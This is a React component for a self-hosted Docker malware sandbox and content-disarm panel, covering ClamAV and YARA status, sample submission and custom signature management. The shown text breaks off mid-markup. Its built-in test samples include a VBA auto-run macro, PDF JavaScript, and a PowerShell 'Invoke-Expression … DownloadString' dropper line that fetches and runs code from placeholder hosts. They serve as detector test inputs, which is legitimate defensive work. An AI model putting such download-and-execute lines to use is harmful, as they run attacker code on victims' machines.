import React, { useState, useEffect, useCallback } from 'react';
import {
  Box,
  ShieldCheck,
  ShieldAlert,
  Upload,
  RefreshCw,
  CheckCircle2,
  AlertTriangle,
  Download,
  Copy,
  Check,
  Trash2,
  Eye,
  FileCode,
  Terminal,
  Lock,
  Cpu,
  History,
  Server,
  Bug,
  Sliders,
  Plus,
  X,
} from 'lucide-react';
import { apiClient } from '../utils/api';

type SandboxProfile = 'strict-airgap' | 'standard-cdr' | 'deep-yara';
type SubView = 'analyze' | 'history' | 'deploy';
type ArtifactKey = 'standaloneComposeYaml' | 'workerDockerfile' | 'yaraRules' | 'fullComposeYaml';

interface DockerSandboxStatus {
  enabled: boolean;
  activeRuntimeMode: 'docker_compose_sidecars' | 'docker_cli_ephemeral' | 'host_fallback_static';
  activeRuntimeLabel: string;
  clamav: {
    host: string;
    port: number;
    reachable: boolean;
    engineReady?: boolean;
    mode?: 'sidecar' | 'local_cli' | 'embedded_signatures';
    activeLabel?: string;
    version: string | null;
    latencyMs: number | null;
    builtinSignatureCount?: number;
    customSignatureCount?: number;
    isCustomConfig?: boolean;
    error: string | null;
  };
  cdrWorker: {
    url: string;
    reachable: boolean;
    yaraEngine: string | null;
    rulesLoaded: boolean;
    nonRootUid: number | null;
    readOnlyRootfs: boolean | null;
    latencyMs: number | null;
    error: string | null;
  };
  dockerEngine: {
    cliModeEnabled: boolean;
    reachable: boolean;
    socketPresent: boolean;
    serverVersion: string | null;
    image: string;
    error: string | null;
  };
  isolationPolicy: {
    networkMode: string;
    readOnlyRootfs: boolean;
    capDropAll: boolean;
    noNewPrivileges: boolean;
    nonRootUser: string;
    memoryLimitMb: number;
    cpuLimit: number;
    pidsLimit: number;
    timeoutMs: number;
    executedSample: false;
  };
  stats: {
    totalRuns: number;
    maliciousCount: number;
    suspiciousCount: number;
    cleanCount: number;
    disarmedCount: number;
    lastRunAt: string | null;
  };
  checkedAt: string;
}

interface DockerSandboxAnalysisResult {
  id: string;
  createdAt: string;
  fileName: string;
  fileSize: number;
  sha256: string;
  md5: string;
  runtimeMode: 'docker_compose_sidecars' | 'docker_cli_ephemeral' | 'host_fallback_static';
  runtimeLabel: string;
  sandboxProfile: SandboxProfile;
  verdict: 'Malicious' | 'Suspicious' | 'Clean';
  threatScore: number;
  magicType: string;
  extensionMismatch: boolean;
  entropy: number;
  highEntropyPacked: boolean;
  chunkEntropy: Array<{ offset: number; length: number; entropy: number }>;
  clamav: {
    scanned: boolean;
    infected: boolean;
    signature: string | null;
    status: 'infected' | 'clean' | 'offline' | 'error';
    engine?: 'clamd_sidecar' | 'local_cli' | 'embedded_signatures';
    signaturesChecked?: number;
    detail: string;
    durationMs: number;
  };
  worker: {
    executedInContainer: boolean;
    engine: string;
    yaraEngine: string;
    durationMs: number;
  };
  archive: {
    isArchive: boolean;
    entryCount: number;
    hasVbaProjectBin: boolean;
    hasEncryptedEntries: boolean;
    suspiciousEntries: string[];
  };
  yaraMatches: Array<{
    rule: string;
    category: string;
    severity: 'critical' | 'high' | 'medium' | 'low';
    mitre: string[];
    author: string;
  }>;
  mitreTechniques: string[];
  suspiciousStrings: string[];
  extractedUrls: string[];
  extractedIps: string[];
  cdr: {
    enabled: boolean;
    removedElementsCount: number;
    actions: string[];
    sanitizedPreview: string | null;
    sanitizedFileName: string | null;
  };
  isolationPolicy: DockerSandboxStatus['isolationPolicy'];
  durationMs: number;
}

interface DockerSandboxHistoryRow {
  id: string;
  createdAt: string;
  fileName: string;
  fileSize: number;
  sha256: string;
  runtimeMode: string;
  sandboxProfile: SandboxProfile;
  verdict: 'Malicious' | 'Suspicious' | 'Clean';
  threatScore: number;
  clamavStatus: string;
  clamavSignature: string | null;
  yaraCount: number;
  entropy: number;
  extensionMismatch: boolean;
  cdrRemovedCount: number;
  durationMs: number;
  result?: DockerSandboxAnalysisResult;
}

interface DeploymentArtifacts {
  quickStartCommands: string[];
  envSnippet: string;
  standaloneComposeYaml: string;
  fullComposeYaml: string;
  workerDockerfile: string;
  yaraRules: string;
}

interface CustomAvSignature {
  id: string;
  name: string;
  sigType: 'sha256' | 'hex' | 'ascii';
  pattern: string;
  severity: 'critical' | 'high' | 'medium';
  createdAt: string;
}

const EICAR_SAMPLE =
  'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';

const SAFE_TEST_SAMPLES: Array<{
  label: string;
  fileName: string;
  mime: string;
  accent: string;
  content: string;
}> = [
  {
    label: 'EICAR Test',
    fileName: 'eicar-av-test.com.txt',
    mime: 'text/plain',
    accent: 'text-red-500',
    content: EICAR_SAMPLE,
  },
  {
    label: 'Macro DOCX',
    fileName: 'invoice_q4_macro.docm',
    mime: 'application/vnd.ms-word.document.macroEnabled.12',
    accent: 'text-amber-500',
    content:
      'vbaProject.bin\nSub AutoOpen()\n  Dim sh: Set sh = CreateObject("WScript.Shell")\n  sh.Run "powershell.exe -EncodedCommand SQBFAFgA http://198.51.100.42/stage.bin"\nEnd Sub',
  },
  {
    label: 'PDF Embedded JS',
    fileName: 'wire_transfer_notice.pdf',
    mime: 'application/pdf',
    accent: 'text-orange-500',
    content:
      '%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JavaScript /JS (app.launchURL("https://example.invalid/payload")) >> endobj\n%%EOF',
  },
  {
    label: 'PowerShell Dropper',
    fileName: 'updater_check.ps1',
    mime: 'text/plain',
    accent: 'text-rose-500',
    content:
      'powershell.exe -ExecutionPolicy Bypass -EncodedCommand JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=\n$s = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("dGVzdA=="))\nInvoke-Expression (New-Object Net.WebClient).DownloadString("http://203.0.113.10/loader.ps1")',
  },
  {
    label: 'Benign File',
    fileName: 'release_notes.txt',
    mime: 'text/plain',
    accent: 'text-emerald-500',
    content:
      'NetSec Appliance Maintenance Notes\nVersion 4.2.1\nAll integrity checks passed with zero active scripts or macros.',
  },
];

function formatBytes(bytes: number): string {
  if (bytes < 1024) return `${bytes} B`;
  if (bytes < 1024 * 1024) return `${(bytes / 1024).toFixed(1)} KB`;
  return `${(bytes / (1024 * 1024)).toFixed(2)} MB`;
}

function verdictTextColor(verdict: string): string {
  if (verdict === 'Malicious') return 'text-red-600 dark:text-red-400';
  if (verdict === 'Suspicious') return 'text-amber-600 dark:text-amber-400';
  return 'text-emerald-600 dark:text-emerald-400';
}

export default function DockerSandboxPanel() {
  const [subView, setSubView] = useState<SubView>('analyze');
  const [status, setStatus] = useState<DockerSandboxStatus | null>(null);
  const [statusLoading, setStatusLoading] = useState(false);

  const [file, setFile] = useState<File | null>(null);
  const [dragActive, setDragActive] = useState(false);
  const [enableCdr, setEnableCdr] = useState(true);
  const [sandboxProfile, setSandboxProfile] = useState<SandboxProfile>('strict-airgap');
  const [analyzing, setAnalyzing] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [result, setResult] = useState<DockerSandboxAnalysisResult | null>(null);

  const [history, setHistory] = useState<DockerSandboxHistoryRow[]>([]);
  const [historyLoading, setHistoryLoading] = useState(false);

  const [artifacts, setArtifacts] = useState<DeploymentArtifacts | null>(null);
  const [selectedArtifact, setSelectedArtifact] = useState<ArtifactKey>('standaloneComposeYaml');
  const [copiedKey, setCopiedKey] = useState<string | null>(null);

  const [configOpen, setConfigOpen] = useState(false);
  const [cfgClamHost, setCfgClamHost] = useState('clamav');
  const [cfgClamPort, setCfgClamPort] = useState('3310');
  const [cfgWorkerUrl, setCfgWorkerUrl] = useState('http://cdr-sandbox-worker:8090');
  const [cfgSaving, setCfgSaving] = useState(false);
  const [cfgNotice, setCfgNotice] = useState<{ type: 'ok' | 'err'; text: string } | null>(null);

  const [customSigs, setCustomSigs] = useState<CustomAvSignature[]>([]);
  const [sigName, setSigName] = useState('');
  const [sigType, setSigType] = useState<'ascii' | 'sha256' | 'hex'>('ascii');
  const [sigPattern, setSigPattern] = useState('');
  const [sigSaving, setSigSaving] = useState(false);
  const [sigError, setSigError] = useState<string | null>(null);

  const fetchStatus = useCallback(async () => {
    setStatusLoading(true);
    try {
      const res = await apiClient.get('/api/sandbox/docker/status');
      setStatus(res.data);
    } catch {
      // ignore transient error
    } finally {
      setStatusLoading(false);
    }
  }, []);

  const fetchHistory = useCallback(async () => {
    setHistoryLoading(true);
    try {
      const res = await apiClient.get('/api/sandbox/docker/history?limit=50');
      setHistory(Array.isArray(res.data?.history) ? res.data.history : []);
    } catch {
      // ignore
    } finally {
      setHistoryLoading(false);
    }
  }, []);

  const fetchArtifacts = useCallback(async () => {
    try {
      const res = await apiClient.get('/api/sandbox/docker/artifacts');
      setArtifacts(res.data);
    } catch {
      // ignore
    }
  }, []);

  const fetchConfig = useCallback(async () => {
    try {
      const res = await apiClient.get('/api/sandbox/docker/config');
      if (res.data?.config) {
        setCfgClamHost(String(res.data.config.clamavHost || 'clamav'));
        setCfgClamPort(String(res.data.config.clamavPort || 3310));
        setCfgWorkerUrl(String(res.data.config.cdrWorkerUrl || 'http://cdr-sandbox-worker:8090'));
      }
      if (Array.isArray(res.data?.signatures)) {
        setCustomSigs(res.data.signatures);
      }
    } catch {
      // ignore
    }
  }, []);

  useEffect(() => {
    fetchStatus();
    fetchHistory();
    fetchArtifacts();
    fetchConfig();
  }, [fetchStatus, fetchHistory, fetchArtifacts, fetchConfig]);

  const handleSaveConfig = async (reset = false) => {
    setCfgSaving(true);
    setCfgNotice(null);
    try {
      const payload = reset
        ? { reset: true }
        : {
            clamavHost: cfgClamHost.trim(),
            clamavPort: Number(cfgClamPort) || 3310,
            cdrWorkerUrl: cfgWorkerUrl.trim(),
          };
      const res = await apiClient.put('/api/sandbox/docker/config', payload);
      if (res.data?.config) {
        setCfgClamHost(String(res.data.config.clamavHost));
        setCfgClamPort(String(res.data.config.clamavPort));
        setCfgWorkerUrl(String(res.data.config.cdrWorkerUrl));
      }
      if (res.data?.status) {
        setStatus(res.data.status);
        const clamOk = res.data.status.clamav?.reachable;
        setCfgNotice({
          type: 'ok',
          text: reset
            ? 'Reverted to default environment endpoints. Built-in AV engine remains active.'
            : clamOk
              ? `Connected to ClamAV daemon at ${res.data.status.clamav.host}:${res.data.status.clamav.port}.`
              : `Saved endpoints. ${res.data.status.clamav.host}:${res.data.status.clamav.port} is not reachable from this host, so the built-in AV signature engine remains active.`,
        });
      }
    } catch (err: any) {
      setCfgNotice({
        type: 'err',
        text: err.response?.data?.error || err.message || 'Failed to save sandbox endpoints.',
      });
    } finally {
      setCfgSaving(false);
    }
  };

  const handleAddSignature = async (e: React.FormEvent) => {
    e.preventDefault();
    setSigSaving(true);
    setSigError(null);
    try {
      const res = await apiClient.post('/api/sandbox/docker/signatures', {
        name: sigName.trim(),
        sigType,
        pattern: sigPattern.trim(),
        severity: 'high',
      });
      if (Array.isArray(res.data?.signatures)) {
        setCustomSigs(res.data.signatures);
      }
      setSigName('');
      setSigPattern('');
      fetchStatus();
    } catch (err: any) {
      setSigError(err.response?.data?.error || err.message || 'Failed to add custom signature.');
    } finally {
      setSigSaving(false);
    }
  };

  const handleDeleteSignature = async (id: string) => {
    try {
      const res = await apiClient.delete(`/api/sandbox/docker/signatures/${encodeURIComponent(id)}`);
      if (Array.isArray(res.data?.signatures)) {
        setCustomSigs(res.data.signatures);
      } else {
        setCustomSigs((prev) => prev.filter((s) => s.id !== id));
      }
      fetchStatus();
    } catch {
      // ignore
    }
  };

  const handleDrag = (e: React.DragEvent) => {
    e.preventDefault();
    e.stopPropagation();
    if (e.type === 'dragenter' || e.type === 'dragover') setDragActive(true);
    else if (e.type === 'dragleave') setDragActive(false);
  };

  const handleDrop = (e: React.DragEvent) => {
    e.preventDefault();
    e.stopPropagation();
    setDragActive(false);
    if (e.dataTransfer.files && e.dataTransfer.files[0]) {
      setFile(e.dataTransfer.files[0]);
      setError(null);
    }
  };

  const handleLoadSample = (sample: (typeof SAFE_TEST_SAMPLES)[number]) => {
    const f = new File([sample.content], sample.fileName, { type: sample.mime });
    setFile(f);
    setError(null);
  };

  const runAnalysis = async () => {
    if (!file) return;
    setAnalyzing(true);
    setError(null);

    const formData = new FormData();
    formData.append('file', file);
    formData.append('enableCdr', String(enableCdr));
    formData.append('sandboxProfile', sandboxProfile);

    try {
      const res = await apiClient.post('/api/sandbox/docker/analyze', formData, {
        headers: { 'Content-Type': 'multipart/form-data' },
      });
      setResult(res.data);
      fetchHistory();
      fetchStatus();
    } catch (err: any) {
      setError(
        err.response?.data?.error ||
          err.message ||
          'Failed to execute Docker sandbox analysis.'
      );
    } finally {
      setAnalyzing(false);
    }
  };

  const handleDeleteHistory = async (id: string) => {
    try {
      await apiClient.delete(`/api/sandbox/docker/history/${encodeURIComponent(id)}`);
      setHistory((prev) => prev.filter((item) => item.id !== id));
      fetchStatus();
    } catch {
      // ignore
    }
  };

  const handleDownloadSanitized = () => {
    if (!result?.cdr.sanitizedPreview) return;
    const blob = new Blob([result.cdr.sanitizedPreview], { type: 'text/plain;charset=utf-8' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = result.cdr.sanitizedFileName || `sanitized_${result.fileName}`;
    a.click();
    URL.revokeObjectURL(url);
  };

  const handleCopyText = (key: string, text: string) => {
    navigator.clipboard.writeText(text).then(() => {
      setCopiedKey(key);
      setTimeout(() => setCopiedKey(null), 1800);
    });
  };

  const handleDownloadArtifact = (filename: string, content: string) => {
    const blob = new Blob([content], { type: 'text/plain;charset=utf-8' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = filename;
    a.click();
    URL.revokeObjectURL(url);
  };

  const artifactMeta: Record<ArtifactKey, { label: string; downloadName: string }> = {
    standaloneComposeYaml: {
      label: 'docker-compose.sandbox.yml',
      downloadName: 'docker-compose.sandbox.yml',
    },
    workerDockerfile: {
      label: 'worker/Dockerfile',
      downloadName: 'Dockerfile',
    },
    yaraRules: {
      label: 'rules/core_malware.yar',
      downloadName: 'core_malware.yar',
    },
    fullComposeYaml: {
      label: 'Full Stack Compose',
      downloadName: 'docker-compose.yml',
    },
  };

  return (
    <div className="space-y-6">
      {/* Runtime Health & Isolation Posture Strip */}
      <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-5 space-y-4">
        <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3">
          <div className="flex items-center gap-3">
            <div className="p-2.5 rounded-xl bg-zinc-100 dark:bg-zinc-800 text-emerald-600 dark:text-emerald-400">
              <Box size={20} />
            </div>
            <div>
              <h4 className="text-sm font-semibold text-zinc-900 dark:text-zinc-100">
                Self-Hosted Docker CDR &amp; Malware Sandbox Environment
              </h4>
              <p className="text-xs text-zinc-500">
                {status?.activeRuntimeLabel || 'Checking ClamAV, CDR Worker, and Docker Engine status...'}
              </p>
            </div>
          </div>

          <div className="flex items-center gap-2 shrink-0">
            <div className="inline-flex p-0.5 rounded-xl bg-zinc-100 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800 text-xs">
              {(
                [
                  { id: 'analyze', label: 'Analyze & Disarm', icon: ShieldCheck },
                  { id: 'history', label: `History (${status?.stats.totalRuns ?? history.length})`, icon: History },
                  { id: 'deploy', label: 'Docker Stack', icon: Terminal },
                ] as const
              ).map((tab) => {
                const Icon = tab.icon;
                return (
                  <button
                    key={tab.id}
                    type="button"
                    onClick={() => setSubView(tab.id)}
                    className={`px-3 py-1.5 rounded-lg font-medium flex items-center gap-1.5 whitespace-nowrap transition-colors ${
                      subView === tab.id
                        ? 'bg-white dark:bg-zinc-800 text-zinc-900 dark:text-zinc-100'
                        : 'text-zinc-500 hover:text-zinc-800 dark:hover:text-zinc-200'
                    }`}
                  >
                    <Icon size={13} />
                    <span>{tab.label}</span>
                  </button>
                );
              })}
            </div>

            <button
              type="button"
              onClick={() => setConfigOpen((prev) => !prev)}
              title="Configure ClamAV endpoint & custom AV signatures"
              className={`px-2.5 py-2 rounded-xl border text-xs font-medium flex items-center gap-1.5 whitespace-nowrap transition-colors ${
                configOpen
                  ? 'border-emerald-500/40 bg-emerald-500/10 text-emerald-600 dark:text-emerald-400'
                  : 'border-zinc-200 dark:border-zinc-800 bg-zinc-50 dark:bg-zinc-950 text-zinc-600 dark:text-zinc-300 hover:text-zinc-900 dark:hover:text-zinc-100'
              }`}
            >
              <Sliders size={13} />
              <span>Engine Config</span>
            </button>

            <button
              type="button"
              onClick={fetchStatus}
              disabled={statusLoading}
              title="Refresh Docker container health"
              className="p-2 rounded-xl border border-zinc-200 dark:border-zinc-800 bg-zinc-50 dark:bg-zinc-950 text-zinc-600 dark:text-zinc-400 hover:text-zinc-900 dark:hover:text-zinc-100 transition-colors"
            >
              <RefreshCw size={14} className={statusLoading ? 'animate-spin' : ''} />
            </button>
          </div>
        </div>

        {/* 4-Column Runtime Telemetry Strip */}
        <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-3 pt-1">
          <div className="p-3.5 rounded-xl bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800">
            <div className="flex items-center justify-between text-[11px] font-mono text-zinc-500 mb-1">
              <span>ClamAV / AV Engine</span>
              <span className="text-emerald-600 dark:text-emerald-400 font-semibold">
                {status?.clamav.reachable ? 'SIDECAR ONLINE' : 'LOCAL ACTIVE'}
              </span>
            </div>
            <p className="text-xs font-mono text-zinc-900 dark:text-zinc-100 truncate">
              {status?.clamav.reachable
                ? `${status.clamav.host}:${status.clamav.port}`
                : status?.clamav.activeLabel || 'Built-in AV Engine'}
            </p>
            <div className="flex items-center justify-between gap-2 mt-1">
              <p className="text-[11px] text-zinc-500 truncate">
                {status?.clamav.reachable
                  ? `${status.clamav.version || 'ClamAV Ready'}${status.clamav.latencyMs != null ? ` (${status.clamav.latencyMs} ms)` : ''}`
                  : `${status?.clamav.host || 'clamav'}:${status?.clamav.port || 3310} sidecar optional`}
              </p>
              <button
                type="button"
                onClick={() => setConfigOpen(true)}
                className="text-[11px] font-medium text-emerald-600 dark:text-emerald-400 hover:underline shrink-0"
              >
                Configure
              </button>
            </div>
          </div>

          <div className="p-3.5 rounded-xl bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800">
            <div className="flex items-center justify-between text-[11px] font-mono text-zinc-500 mb-1">
              <span>CDR &amp; YARA Worker</span>
              <span className="text-emerald-600 dark:text-emerald-400 font-semibold">
                {status?.cdrWorker.reachable ? 'SIDECAR ONLINE' : 'LOCAL ACTIVE'}
              </span>
            </div>
            <p className="text-xs font-mono text-zinc-900 dark:text-zinc-100 truncate">
              {status?.cdrWorker.reachable
                ? status.cdrWorker.url
                : 'In-Process Static & CDR Engine'}
            </p>
            <p className="text-[11px] text-zinc-500 mt-1 truncate">
              {status?.cdrWorker.reachable
                ? `UID ${status.cdrWorker.nonRootUid ?? 10001} · ${status.cdrWorker.yaraEngine}`
                : 'YARA, entropy, archive & CDR active'}
            </p>
          </div>

          <div className="p-3.5 rounded-xl bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800">
            <div className="flex items-center justify-between text-[11px] font-mono text-zinc-500 mb-1">
              <span>Docker Isolation</span>
              <span className="text-emerald-600 dark:text-emerald-400 font-semibold">HARDENED</span>
            </div>
            <p className="text-xs font-mono text-zinc-900 dark:text-zinc-100 truncate">
              read-only · cap-drop=ALL
            </p>
            <p className="text-[11px] text-zinc-500 mt-1 truncate tabular-nums">
              {status?.isolationPolicy.memoryLimitMb ?? 512}MB · {status?.isolationPolicy.pidsLimit ?? 64} PIDs · zero egress
            </p>
          </div>

          <div className="p-3.5 rounded-xl bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800">
            <div className="flex items-center justify-between text-[11px] font-mono text-zinc-500 mb-1">
              <span>Sandbox Ledger</span>
              <span className="text-zinc-600 dark:text-zinc-400 font-semibold tabular-nums">
                {status?.stats.totalRuns ?? 0} RUNS
              </span>
            </div>
            <p className="text-xs font-mono text-zinc-900 dark:text-zinc-100 tabular-nums">
              {status?.stats.maliciousCount ?? 0} Malicious · {status?.stats.disarmedCount ?? 0} Disarmed
            </p>
            <p className="text-[11px] text-zinc-500 mt-1 truncate">
              {status?.stats.lastRunAt
                ? `Last run ${new Date(status.stats.lastRunAt).toLocaleTimeString()}`
                : 'No samples analyzed yet'}
            </p>
          </div>
        </div>

        {/* Collapsible Sidecar Connection & Custom AV Signatures Drawer */}
        {configOpen && (
          <div className="pt-4 border-t border-zinc-200 dark:border-zinc-800 grid grid-cols-1 lg:grid-cols-2 gap-5">
            {/* Left: Sidecar Endpoint Override */}
            <div className="p-4 rounded-xl bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800 space-y-3">
              <div className="flex items-center justify-between">
                <div>
                  <h5 className="text-xs font-semibold text-zinc-900 dark:text-zinc-100">
                    Remote / Self-Hosted Sidecar Endpoints
                  </h5>
                  <p className="text-[11px] text-zinc-500">
                    Connect a live ClamAV daemon or CDR worker container; when unreachable, the built-in AV engine runs automatically.
                  </p>
                </div>
                <button
                  type="button"
                  onClick={() => setConfigOpen(false)}
                  className="p-1 rounded-lg text-zinc-400 hover:text-zinc-700 dark:hover:text-zinc-200"
                  aria-label="Close engine configuration"
                >
                  <X size={14} />
                </button>
              </div>

              <div className="grid grid-cols-1 sm:grid-cols-3 gap-2.5">
                <div className="sm:col-span-2">
                  <label className="block text-[11px] font-mono text-zinc-500 mb-1">ClamAV Host</label>
                  <input
                    type="text"
                    value={cfgClamHost}
                    onChange={(e) => setCfgClamHost(e.target.value)}
                    placeholder="clamav or 127.0.0.1"
                    className="w-full px-2.5 py-1.5 rounded-lg text-xs font-mono bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 text-zinc-900 dark:text-zinc-100 focus:outline-none focus:ring-1 focus:ring-emerald-500"
                  />
                </div>
                <div>
                  <label className="block text-[11px] font-mono text-zinc-500 mb-1">Port</label>
                  <input
                    type="number"
                    min={1}
                    max={65535}
                    value={cfgClamPort}
                    onChange={(e) => setCfgClamPort(e.target.value)}
                    className="w-full px-2.5 py-1.5 rounded-lg text-xs font-mono bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 text-zinc-900 dark:text-zinc-100 focus:outline-none focus:ring-1 focus:ring-emerald-500"
                  />
                </div>
              </div>

              <div>
                <label className="block text-[11px] font-mono text-zinc-500 mb-1">CDR Worker HTTP URL</label>
                <input
                  type="text"
                  value={cfgWorkerUrl}
                  onChange={(e) => setCfgWorkerUrl(e.target.value)}
                  placeholder="http://cdr-sandbox-worker:8090"
                  className="w-full px-2.5 py-1.5 rounded-lg text-xs font-mono bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 text-zinc-900 dark:text-zinc-100 focus:outline-none focus:ring-1 focus:ring-emerald-500"
                />
              </div>

              {cfgNotice && (
                <p
                  className={`text-[11px] ${
                    cfgNotice.type === 'err'
                      ? 'text-red-500'
                      : 'text-emerald-600 dark:text-emerald-400'
                  }`}
                >
                  {cfgNotice.text}
                </p>
              )}

              <div className="flex flex-wrap items-center gap-2 pt-1">
                <button
                  type="button"
                  disabled={cfgSaving}
                  onClick={() => handleSaveConfig(false)}
                  className="px-3 py-1.5 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-medium disabled:opacity-50 transition-colors"
                >
                  {cfgSaving ? 'Testing...' : 'Test & Save Endpoints'}
                </button>
                <button
                  type="button"
                  disabled={cfgSaving}
                  onClick={() => handleSaveConfig(true)}
                  className="px-3 py-1.5 rounded-lg border border-zinc-200 dark:border-zinc-700 text-xs font-medium text-zinc-600 dark:text-zinc-300 hover:bg-zinc-100 dark:hover:bg-zinc-800 transition-colors"
                >
                  Reset Defaults
                </button>
                <button
                  type="button"
                  onClick={() => {
                    setSubView('deploy');
                    setConfigOpen(false);
                  }}
                  className="ml-auto text-[11px] font-medium text-emerald-600 dark:text-emerald-400 hover:underline"
                >
                  View Docker Compose Stack
                </button>
              </div>
            </div>

            {/* Right: Custom Local AV Signatures */}
            <div className="p-4 rounded-xl bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800 space-y-3">
              <div>
                <h5 className="text-xs font-semibold text-zinc-900 dark:text-zinc-100">
                  Custom AV Signatures ({customSigs.length} custom · {status?.clamav.builtinSignatureCount ?? 16} built-in)
                </h5>
                <p className="text-[11px] text-zinc-500">
                  Add custom SHA-256 hashes, hex byte sequences, or text indicators checked during every local AV scan.
                </p>
              </div>

              <form onSubmit={handleAddSignature} className="space-y-2">
                <div className="grid grid-cols-1 sm:grid-cols-3 gap-2">
                  <input
                    type="text"
                    value={sigName}
                    onChange={(e) => setSigName(e.target.value)}
                    placeholder="Custom.Trojan.IOC-1"
                    required
                    className="sm:col-span-2 px-2.5 py-1.5 rounded-lg text-xs font-mono bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 text-zinc-900 dark:text-zinc-100 focus:outline-none focus:ring-1 focus:ring-emerald-500"
                  />
                  <select
                    value={sigType}
                    onChange={(e) => setSigType(e.target.value as 'ascii' | 'sha256' | 'hex')}
                    className="px-2.5 py-1.5 rounded-lg text-xs bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 text-zinc-800 dark:text-zinc-200 focus:outline-none focus:ring-1 focus:ring-emerald-500"
                  >
                    <option value="ascii">Text Pattern</option>
                    <option value="sha256">SHA-256 Hash</option>
                    <option value="hex">Hex Bytes</option>
                  </select>
                </div>
                <div className="flex items-center gap-2">
                  <input
                    type="text"
                    value={sigPattern}
                    onChange={(e) => setSigPattern(e.target.value)}
                    placeholder={
                      sigType === 'sha256'
                        ? '64-char hex SHA-256 digest'
                        : sigType === 'hex'
                          ? '4d5a900003000000'
                          : 'malicious-beacon-marker'
                    }
                    required
                    className="flex-1 px-2.5 py-1.5 rounded-lg text-xs font-mono bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 text-zinc-900 dark:text-zinc-100 focus:outline-none focus:ring-1 focus:ring-emerald-500"
                  />
                  <button
                    type="submit"
                    disabled={sigSaving}
                    className="px-3 py-1.5 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-medium flex items-center gap-1 whitespace-nowrap disabled:opacity-50 transition-colors"
                  >
                    <Plus size={13} />
                    <span>Add</span>
                  </button>
                </div>
                {sigError && <p className="text-[11px] text-red-500">{sigError}</p>}
              </form>

              {customSigs.length > 0 && (
                <div className="max-h-28 overflow-y-auto space-y-1.5 pt-1">
                  {customSigs.map((s) => (
                    <div
                      key={s.id}
                      className="flex items-center justify-between gap-2 px-2.5 py-1.5 rounded-lg bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 text-[11px] font-mono"
                    >
                      <div className="min-w-0 truncate">
                        <span className="font-semibold text-zinc-900 dark:text-zinc-100">{s.name}</span>
                        <span className="text-zinc-500 ml-1.5">
                          [{s.sigType}] {s.pattern}
                        </span>
                      </div>
                      <button
                        type="button"
                        onClick={() => handleDeleteSignature(s.id)}
                        className="text-zinc-400 hover:text-red-500 shrink-0"
                        title="Remove custom signature"
                      >
                        <Trash2 size={12} />
                      </button>
                    </div>
                  ))}
                </div>
              )}
            </div>
          </div>
        )}
      </div>

      {/* SUBVIEW 1: ANALYZE & DISARM */}
      {subView === 'analyze' && (
        <div className="space-y-6">
          <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-6 space-y-5">
            <div className="flex flex-col lg:flex-row lg:items-center justify-between gap-4">
              <div>
                <h4 className="text-sm font-semibold text-zinc-900 dark:text-zinc-100">
                  Submit Untrusted Sample to Isolated Docker CDR &amp; Malware Sandbox
                </h4>
                <p className="text-xs text-zinc-500 mt-0.5">
                  Performs ClamAV signature scanning, YARA rule evaluation, Shannon entropy &amp; magic-byte spoofing checks, archive inspection, and Content Disarm &amp; Reconstruction without executing the file.
                </p>
              </div>

              <div className="flex flex-wrap items-center gap-3 shrink-0">
                <select
                  value={sandboxProfile}
                  onChange={(e) => setSandboxProfile(e.target.value as SandboxProfile)}
                  aria-label="Docker isolation profile"
                  className="px-3 py-2 rounded-xl text-xs font-medium bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800 text-zinc-800 dark:text-zinc-200 focus:outline-none focus:ring-1 focus:ring-emerald-500"
                >
                  <option value="strict-airgap">Profile: Strict Air-Gap (network=none)</option>
                  <option value="standard-cdr">Profile: Standard CDR Reconstruction</option>
                  <option value="deep-yara">Profile: Deep YARA &amp; Binary Triage</option>
                </select>

                <label className="flex items-center gap-2 cursor-pointer select-none px-3 py-2 rounded-xl bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800 text-xs font-medium text-zinc-800 dark:text-zinc-200 whitespace-nowrap">
                  <input
                    type="checkbox"
                    checked={enableCdr}
                    onChange={(e) => setEnableCdr(e.target.checked)}
                    className="w-3.5 h-3.5 text-emerald-600 rounded focus:ring-emerald-500"
                  />
                  <span>CDR Sanitize</span>
                </label>
              </div>
            </div>

            {/* File Dropzone */}
            <div
              className={`relative border-2 border-dashed rounded-2xl p-7 text-center transition-colors ${
                dragActive
                  ? 'border-emerald-500 bg-emerald-500/5'
                  : 'border-zinc-200 dark:border-zinc-800 hover:border-zinc-300 dark:hover:border-zinc-700'
              }`}
              onDragEnter={handleDrag}
              onDragLeave={handleDrag}
              onDragOver={handleDrag}
              onDrop={handleDrop}
            >
              <input
                type="file"
                className="absolute inset-0 w-full h-full opacity-0 cursor-pointer"
                onChange={(e) => {
                  if (e.target.files && e.target.files[0]) {
